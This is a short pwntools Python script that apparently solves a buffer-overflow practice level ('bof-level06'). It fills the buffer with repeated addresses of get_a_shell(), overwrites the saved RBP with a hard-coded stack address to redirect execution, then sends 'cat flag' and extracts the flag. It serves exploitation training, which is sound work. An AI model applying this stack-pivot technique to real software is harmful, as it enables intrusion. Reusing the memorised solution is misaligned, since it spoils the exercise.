#!/usr/bin/env python
import re
from pwn import *

e = ELF('./bof-level06')
p = e.process(env={})

# exploit the program!

# First fill the buffer with the address of get_a_shell() repeated several times
# then overwrite the saved RBP with a pointer back into the buffer.
# This makes RBP point to the controlled buffer region.
# so when the program runs, the execution eventually lands on
# one of the get_a_shell() addresses.

buffer_addr = 0x7fffffffec10
addr_get_a_shell = p64(e.symbols['get_a_shell'])

payload = addr_get_a_shell * 16
payload += p64(buffer_addr)

p.send(payload)

# get the flag
# p.interactive()
sleep(0.5)
p.sendline(b"cat flag")
flag = re.search(br'candl\{[ -z|~]*}', p.recvregex(br'candl\{[ -z|~]*}')).group(0)
print(flag)
